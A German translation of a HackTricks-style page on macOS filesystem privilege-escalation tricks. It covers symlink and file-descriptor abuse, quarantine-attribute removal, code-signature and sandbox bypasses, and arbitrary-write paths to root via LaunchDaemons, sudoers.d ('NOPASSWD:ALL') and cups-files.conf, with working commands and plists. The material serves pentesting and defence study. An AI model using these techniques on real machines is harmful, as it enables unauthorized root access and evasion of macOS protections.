# <span class="translation-source-anchor" id="macos-fs-tricks"></span>macOS-Dateisystem-Tricks

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>Kombinationen von POSIX-Berechtigungen

Bei einem **Verzeichnis** bedeuten die drei Berechtigungsbits etwas anderes als bei einer regulären Datei. `chmod(1)` bezeichnet das Ausführungsbit bei Anwendung auf ein Verzeichnis als „**Suche**“:<sup>[[2]](#references)</sup>

> `0100` Bei Dateien wird die Ausführung durch den Eigentümer erlaubt. Bei Verzeichnissen wird dem Eigentümer die **Suche** im Verzeichnis erlaubt.

- **Lesen** – man kann die Verzeichniseinträge **auflisten** (die Namen anzeigen).
- **Schreiben** – man kann **Einträge im Verzeichnis erstellen, umbenennen und löschen** . Beachten Sie, dass dies eine Eigenschaft des *übergeordneten* Verzeichnisses und nicht der Datei ist: Sie können eine Datei löschen, die Sie weder lesen noch bearbeiten können, solange Sie Schreibrechte für ihr übergeordnetes Verzeichnis haben.
  - Um ein **Unterverzeichnis** zu löschen, muss es leer sein. Dazu müssen wiederum ausreichende Rechte vorhanden sein, um alles darin zu entfernen.
  - Wenn das Verzeichnis das **Sticky-Bit** (`S_ISVTX`, wie `/tmp`) hat, ist dies eingeschränkt – laut POSIX darf ein Prozess darin Dateien nur dann entfernen oder umbenennen, wenn er Eigentümer der Datei oder des Verzeichnisses ist oder über die entsprechenden Berechtigungen verfügt.<sup>[[1]](#references)</sup>
- **Ausführen / Suchen** – Sie dürfen das Verzeichnis **durchlaufen** . Bei der Auflösung eines Pfadnamens wird jede Komponente „in dem von ihrer Vorgängerkomponente angegebenen Verzeichnis“ gesucht. Daher führt **der Verlust der Suchrechte für eine beliebige einzelne Komponente des Pfadpräfixes dazu, dass alles darunter über den Pfad unerreichbar wird**, selbst wenn die Blattdatei selbst für alle lesbar ist.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>Gefährliche Kombinationen

**So überschreiben Sie eine Datei/einen Ordner im Besitz von root**, wenn:

- der **Eigentümer des Verzeichnisses** eines übergeordneten Verzeichnisses im Pfad der Benutzer ist
- der **Eigentümer des Verzeichnisses** eines übergeordneten Verzeichnisses im Pfad eine **Benutzergruppe** mit **Schreibzugriff** ist
- eine **Benutzergruppe** **Schreibzugriff** auf die **Datei** hat

Mit einer der vorherigen Kombinationen könnte ein Angreifer am erwarteten Pfad einen **symbolischen oder festen Link** **einschleusen** , um beliebige Dateien mit erhöhten Rechten zu überschreiben.

### <span class="translation-source-anchor" id="folder-root-rx-special-case"></span>Sonderfall: Stammverzeichnis des Ordners mit R+X

Das ergibt sich direkt aus der obigen Regel zur Pfadnamensauflösung. Wenn ein **Verzeichnis R+X nur für root freigibt**, sind die darin enthaltenen Dateien für alle anderen *über den Pfad* unerreichbar – die **eigenen Berechtigungsbits der Dateien können jedoch weiterhin großzügig gesetzt sein**. Nur das Verzeichnis steht ihnen im Weg.

Jeder Mechanismus, mit dem man die Datei **aus diesem Verzeichnis herausbekommt** – etwa ein privilegierter Prozess, der einen vom Angreifer gewählten Pfad an einen Ort **verschiebt/umbenennt/kopiert** , den Sie *durchlaufen können* – ermöglicht daher beliebiges Lesen, ohne dass die Berechtigungen der Datei selbst umgangen werden müssen:

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

Suchen Sie nach privilegierten Prozessen, die Dateien verschieben (Installationsprogramme, Log-Rotatoren, Absturz- oder Diagnoseerfassung, Sicherungs- und „Export“-Funktionen) und einen Quellpfad von einem Benutzer mit geringeren Rechten akzeptieren.

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>Symbolischer Link / Fester Link

### <span class="translation-source-anchor" id="permissive-filefolder"></span>Freizügig berechtigte Datei/Ordner

Wenn ein privilegierter Prozess Daten in eine **Datei** schreibt, die von einem **Benutzer mit geringeren Rechten** **kontrolliert** oder zuvor von einem Benutzer mit geringeren Rechten **erstellt** worden sein könnte. Der Benutzer könnte es einfach per symbolischem Link oder Hardlink auf eine andere Datei **verweisen lassen** , und der privilegierte Prozess würde in diese Datei schreiben.

Prüfen Sie die anderen Abschnitte darauf, wo ein Angreifer **beliebige Schreibzugriffe missbrauchen könnte, um seine Berechtigungen auszuweiten**.

### <span class="translation-source-anchor" id="open-o_nofollow"></span>`O_NOFOLLOW` öffnen

Laut [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html): *„Wenn `O_NOFOLLOW` in der Maske verwendet wird und die an `open()` übergebene Zieldatei ein symbolischer Link ist, schlägt `open()` fehl.“* Nur die **letzte** Komponente wird geprüft — jede **mittlere** Komponente wird weiterhin aufgelöst und verfolgt. Ein Entwickler, der einen Schreibzugriff mit `O_NOFOLLOW` „geschützt“ hat, kann also weiterhin angegriffen werden, indem ein symbolischer Link in einem beliebigen **übergeordneten Verzeichnis** des Zielpfads angelegt wird.<sup>[[3]](#references)</sup>

Dieselbe Manpage dokumentiert die Flags, die diese Lücke tatsächlich schließen:<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *„Wenn … eine beliebige Komponente des an `open()` übergebenen Pfads ein symbolischer Link ist, schlägt `open()` fehl.“*
- **`O_RESOLVE_BENEATH`** — *„Wenn … die angegebene Pfadauflösung das mit dem Dateideskriptor verknüpfte Verzeichnis verlässt, schlägt `openat()` fehl.“*

Andernfalls bleiben `openat()` relativ zu einem Verzeichnis-FD, den Sie bereits validiert haben, oder `realpath()` plus erneute Validierung als Möglichkeiten, um Änderungen an symbolischen Links mitten im Pfad zu verhindern.

## .fileloc

Dateien mit der Erweiterung **`.fileloc`** können auf andere Anwendungen oder Binärdateien verweisen, sodass beim Öffnen die betreffende Anwendung/Binärdatei ausgeführt wird.\
Beispiel:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="file-descriptors"></span>Dateideskriptoren

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>FD-Leck (kein `O_CLOEXEC`)

Wenn ein Aufruf von `open` nicht das Flag `O_CLOEXEC` enthält, wird der Dateideskriptor an den Kindprozess vererbt. Öffnet also ein privilegierter Prozess eine privilegierte Datei und führt einen vom Angreifer kontrollierten Prozess aus, **erbt der Angreifer den FD für die privilegierte Datei**.

Das klassische Beispiel ist die **`DYLD_PRINT_TO_FILE`-LPE in OS X 10.10** ([SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)):<sup>[[4]](#references)</sup>

- `dyld` berücksichtigte `DYLD_PRINT_TO_FILE=/path` sogar in **eingeschränkten (suid-root-)Binärdateien**, weil diese bestimmte Variable außerhalb von `processDyldEnvironmentVariable()` ausgewertet wurde.
- Es führte `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)` aus und **erstellte dadurch eine root-eigene Datei an einem beliebigen Pfad**.
- Der FD wurde **nie geschlossen und hatte kein Close-on-exec-Flag**, sodass jeder Kindprozess der suid-Binärdatei einen **beschreibbaren FD für eine root-eigene Datei** erbte.
- Wurde beispielsweise `DYLD_PRINT_TO_FILE=/etc/target suid_binary` ausgeführt und anschließend im Kindprozess die Nummer des geerbten FD ausgelesen, waren beliebige Schreibzugriffe auf root-eigene Dateien möglich; `fcntl(fd, F_SETFL, 0)` entfernte sogar `O_APPEND`, sodass sich die Datei überschreiben statt nur erweitern ließ.

Dasselbe Muster tritt immer dann auf, wenn ein privilegierter Prozess eine Datei **vor** dem `exec` eines von Ihnen kontrollierten Programms öffnet (Hilfsprogramme, `crontab`-ähnliche Editoren, die über `$EDITOR` aufgerufen werden, Protokoll-/Debugdateien, die über einen Umgebungsvariablenpfad geöffnet werden usw.). Listen Sie die geerbten FDs mit folgendem Befehl auf:

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

Alles über `2`, das auf eine Datei verweist, die Sie nicht selbst öffnen können, ist eine Primitive für beliebige Schreib- (oder Lese-)Zugriffe.

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>Quarantäne-Xattr-Tricks vermeiden

### <span class="translation-source-anchor" id="remove-it"></span>Entfernen

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>uchg- / uchange- / uimmutable-Flag

Wenn eine Datei/ein Ordner dieses unveränderliche Attribut hat, kann kein erweitertes Attribut darauf gesetzt werden.

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>Dateisysteme ohne Unterstützung für erweiterte Attribute

Nicht jedes Dateisystem, das macOS einbinden kann, speichert **erweiterte Attribute** nativ. HFS+ und APFS unterstützen sie; **FAT32, exFAT und (die meisten) NFS-Einbindungen hingegen nicht** — macOS emuliert sie, indem es eine **AppleDouble** -Begleitdatei namens `._<filename>` schreibt ([The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)).<sup>[[5]](#references)</sup>

Das ist für Quarantäne relevant, da das erweiterte Attribut nur erhalten bleibt, wenn es tatsächlich auf dasselbe Volume geschrieben **und wieder ausgelesen** werden kann:

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

Wird das Volume später über einen Pfad ausgelesen, der die Begleitdatei `._` ignoriert (oder wird die Begleitdatei entfernt/gelöscht), kommt die Datei **ohne Quarantänekennzeichnung** an — und eine nicht unter Quarantäne stehende `.app` reicht aus, um der App Sandbox zu entkommen, wie unter [macOS Sandbox Debug & Bypass](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute) beschrieben.

### <span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>Verhalten von writeextattr-ACL und AppleDouble-Quarantäne

Das Beispiel zur `writeextattr`-ACL, den AppleDouble-Mechanismus `com.apple.acl.text` sowie die Schritte zum Erstellen und Validieren der Begleitdatei werden unter [Reproduktion der AppleDouble-/ACL-Quarantäneumgehung](macos-appledouble-acl-quarantine-bypass.md) beschrieben.

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>Signaturprüfungen umgehen

### <span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>Prüfungen auf Plattform-Binärdateien umgehen

Bei manchen Sicherheitsprüfungen wird geprüft, ob es sich bei der Binärdatei um eine **Plattform-Binärdatei** handelt, beispielsweise um eine Verbindung zu einem XPC-Dienst zu erlauben. Wie jedoch in einer Umgehung unter https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/ gezeigt wird, lässt sich diese Prüfung umgehen, indem man eine Plattform-Binärdatei (etwa /bin/ls) verwendet und den Exploit über dyld mithilfe einer Umgebungsvariable einschleust. Die Variable `DYLD_INSERT_LIBRARIES`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>Die Flags `CS_REQUIRE_LV` und `CS_FORCED_LV` umgehen

Eine ausgeführte Binärdatei kann ihre eigenen Flags ändern, um Prüfungen zu umgehen, zum Beispiel mit folgendem Code:<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>Codesignaturen umgehen

Bundles enthalten die Datei **`_CodeSignature/CodeResources`** , die den **Hash** jeder einzelnen **Datei** im **Bundle** enthält. Beachten Sie, dass der Hash von CodeResources ebenfalls **in die ausführbare Datei eingebettet** ist; auch daran können wir also nichts ändern.

Es gibt jedoch einige Dateien, deren Signatur nicht geprüft wird. Diese sind in der Plist mit dem Schlüssel omit gekennzeichnet, zum Beispiel:

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

Die Signatur einer Ressource lässt sich über die Kommandozeile wie folgt berechnen:

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>DMGs einbinden

Ein Benutzer kann ein selbst erstelltes DMG sogar über einige vorhandene Ordner einbinden. So kann man ein benutzerdefiniertes DMG-Paket mit eigenen Inhalten erstellen:

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

Normalerweise bindet macOS Datenträger ein, indem es mit dem Mach-Dienst `com.apple.DiskArbitrarion.diskarbitrariond` kommuniziert (bereitgestellt von `/usr/libexec/diskarbitrationd`). Wenn Sie den Parameter `-d` zur LaunchDaemons-Plist-Datei hinzufügen und den Dienst neu starten, speichert er Protokolle unter `/var/log/diskarbitrationd.log`.\
Es ist jedoch möglich, Tools wie `hdik` und `hdiutil` zu verwenden, um direkt mit dem Kext `com.apple.driver.DiskImages` zu kommunizieren.

## <span class="translation-source-anchor" id="arbitrary-writes"></span>Beliebige Schreibvorgänge

### <span class="translation-source-anchor" id="periodic-sh-scripts"></span>Periodische Shell-Skripte

Wenn Ihr Skript als **Shell-Skript** interpretiert werden kann, können Sie das Shell-Skript **`/etc/periodic/daily/999.local`** überschreiben, das täglich ausgeführt wird.

Sie können die Ausführung dieses Skripts **vortäuschen** mit: **`sudo periodic daily`**

### <span class="translation-source-anchor" id="daemons"></span>Hintergrunddienste

Schreiben Sie einen beliebigen **LaunchDaemon** wie **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`** mit einer Plist-Datei, die ein beliebiges Skript ausführt, zum Beispiel:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

Erstellen Sie einfach das Skript `/Applications/Scripts/privesc.sh` mit den **Befehlen** , die Sie als Root ausführen möchten.

### <span class="translation-source-anchor" id="sudoers-file"></span>Sudoers-Datei

Wenn Sie **beliebige Schreibrechte** haben, können Sie eine Datei im Ordner **`/etc/sudoers.d/`** erstellen, die Ihnen **sudo** -Berechtigungen gewährt.

### <span class="translation-source-anchor" id="path-files"></span>PATH-Dateien

Die Datei **`/etc/paths`** ist eine der wichtigsten Dateien, die die PATH-Umgebungsvariable befüllen. Sie müssen Root sein, um sie zu überschreiben. Wenn jedoch ein Skript eines **privilegierten Prozesses** einen **Befehl ohne vollständigen Pfad** ausführt, können Sie ihn möglicherweise **abfangen** , indem Sie diese Datei ändern.

Sie können auch Dateien in **`/etc/paths.d`** schreiben, um der Umgebungsvariable `PATH` neue Ordner hinzuzufügen.

### cups-files.conf

Diese Technik wurde in [diesem Bericht](https://www.kandji.io/blog/macos-audit-story-part1) verwendet.<sup>[[8]](#references)</sup>

Erstellen Sie die Datei `/etc/cups/cups-files.conf` mit folgendem Inhalt:

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

Dadurch wird die Datei `/etc/sudoers.d/lpe` mit den Berechtigungen 777 erstellt. Der zusätzliche Unsinn am Ende dient dazu, die Erstellung des Fehlerprotokolls auszulösen.

Schreiben Sie anschließend die erforderliche Konfiguration zur Rechteausweitung in `/etc/sudoers.d/lpe`, etwa `%staff ALL=(ALL) NOPASSWD:ALL`.

Ändern Sie anschließend die Datei `/etc/cups/cups-files.conf` erneut und geben Sie `LogFilePerm 700` an, damit die neue Sudoers-Datei gültig wird, indem Sie `cupsctl` aufrufen.

### <span class="translation-source-anchor" id="sandbox-escape"></span>Sandbox-Ausbruch

Es ist möglich, mit beliebigen Schreibrechten im Dateisystem aus der macOS-Sandbox auszubrechen. Beispiele finden Sie auf der Seite [Autostart unter macOS](../../../../macos-auto-start-locations.md). Eine gängige Methode besteht jedoch darin, eine Terminal-Einstellungsdatei unter `~/Library/Preferences/com.apple.Terminal.plist` zu schreiben, die beim Start einen Befehl ausführt, und sie mit `open` aufzurufen.

## <span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>Beschreibbare Dateien als andere Benutzer erstellen

Ein sehr häufiges Privesc-Mittel besteht darin, einen **privilegierten Prozess eine Datei für dich erstellen zu lassen** in einem Verzeichnis, das du kontrollierst, und anschließend **Schreibzugriff** auf diese Datei zu behalten. Dazu sind zwei Dinge erforderlich:

1. Ein Verzeichnis, das dir gehört (oder in dem du eine **vererbbare ACL** festlegen kannst), sodass alles, was darin erstellt wird, deine Berechtigungen erbt.
2. Ein privilegierter/`suid`-Prozess, dem mitgeteilt werden kann, **wo** er eine Datei erstellen soll – typischerweise über eine Debugging-/Logging-Umgebungsvariable, eine Konfigurationsdatei oder die XPC-API eines Hilfsprogramms.

Der Teil mit der **vererbbaren ACL** sorgt dafür, dass die erstellte Datei für dich beschreibbar ist, obwohl sie einem anderen Benutzer gehört. Die Vererbungsflags `file_inherit` / `directory_inherit` sind in [`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) dokumentiert:<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

Jetzt ist jede Datei, die ein privilegierter Prozess in `$DIRNAME` erstellt, **für dich beschreibbar**. Wenn dieses Verzeichnis außerdem ein Ort ist, dessen Inhalt später **als Root ausgeführt** wird (`/etc/periodic/*`, `/etc/cron.d`, `/etc/sudoers.d`, ein LaunchDaemon-Verzeichnis ...), führt das direkt zu einer Root-Eskalation. In den obigen Abschnitten [Sudoers-Datei](#sudoers-file) und [cups-files.conf](#cups-filesconf) erfährst du, was du in die Datei schreiben kannst.

Ein vollständig ausgearbeitetes Beispiel für die Kette „Eine Umgebungsvariable veranlasst einen Root-Prozess, eine Datei zu erstellen, und der FD wird an dich weitergegeben“ findest du oben unter [FD weitergeben (ohne `O_CLOEXEC`)](#leak-fd-no-o_cloexec).

## <span class="translation-source-anchor" id="posix-shared-memory"></span>Gemeinsam genutzter POSIX-Speicher

**POSIX Shared Memory** ermöglicht Prozessen auf POSIX-kompatiblen Betriebssystemen den Zugriff auf einen gemeinsamen Speicherbereich und damit eine schnellere Kommunikation als mit anderen Methoden der Interprozesskommunikation. Dazu wird mit `shm_open()` ein Shared-Memory-Objekt erstellt oder geöffnet, seine Größe mit `ftruncate()` festgelegt und es mithilfe von `mmap()` in den Adressraum des Prozesses eingeblendet. Prozesse können dann direkt aus diesem Speicherbereich lesen und in ihn schreiben. Um gleichzeitige Zugriffe zu verwalten und Datenkorruption zu verhindern, werden häufig Synchronisierungsmechanismen wie Mutexes oder Semaphoren verwendet. Schließlich heben Prozesse die Speicherzuordnung mit `munmap()` auf, schließen den Shared Memory mit `close()` und entfernen das Speicherobjekt optional mit `shm_unlink()`. Dieses System eignet sich besonders gut für eine effiziente, schnelle IPC in Umgebungen, in denen mehrere Prozesse schnell auf gemeinsam genutzte Daten zugreifen müssen.

<details>

<summary>Codebeispiel für den Producer</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>Codebeispiel für den Consumer</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>Geschützte Deskriptoren in macOS

**Geschützte Deskriptoren in macOS** sind eine in macOS eingeführte Sicherheitsfunktion, die die Sicherheit und Zuverlässigkeit von **Dateideskriptoroperationen** in Benutzeranwendungen verbessern soll. Diese geschützten Deskriptoren ermöglichen es, Dateideskriptoren bestimmte Einschränkungen oder „Schutzvorkehrungen“ zuzuordnen, die vom Kernel durchgesetzt werden.

Diese Funktion ist besonders nützlich, um bestimmte Arten von Sicherheitslücken wie **unbefugten Dateizugriff** oder **Race Conditions** zu verhindern. Solche Sicherheitslücken treten beispielsweise auf, wenn ein Thread auf eine Dateibeschreibung zugreift und dadurch **einem anderen verwundbaren Thread Zugriff darauf gewährt** , oder wenn ein verwundbarer Kindprozess einen Dateideskriptor **erbt** . Zu dieser Funktion gehören unter anderem folgende Funktionen:

- `guarded_open_np`: Öffnet einen Dateideskriptor mit einer Schutzvorkehrung
- `guarded_close_np`: Schließt ihn
- `change_fdguard_np`: Guard-Flags eines Dateideskriptors ändern (auch den Guard-Schutz entfernen)

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [POSIX.1-2024 — Basisdefinitionen, Kap. 4 (Dateizugriffsberechtigungen, Verzeichnisschutz, Pfadnamenauflösung)](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [Manpage zu `chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) (Verzeichnis-Such-/Ausführungsbit, ACL-Vererbungsflags)
- [3] [Manpage zu `open(2)`](https://keith.github.io/xcode-man-pages/open.2.html) (`O_NOFOLLOW`, `O_NOFOLLOW_ANY`, `O_RESOLVE_BENEATH`)
- [4] [SektionEins – Lokale Rechteausweitung über DYLD_PRINT_TO_FILE in OS X 10.10](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html) (durchgesickerter Dateideskriptor ohne close-on-exec)
- [5] [The Eclectic Light Company – Welche Dateisysteme und Cloud-Dienste erhalten erweiterte Attribute?](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) – Eine neue Ära von macOS-Sandbox-Ausbrüchen](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji – Aufdeckung von Apple-Sicherheitslücken: Der Audit-Bericht zu diskarbitrationd und storagekitd, Teil 1](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
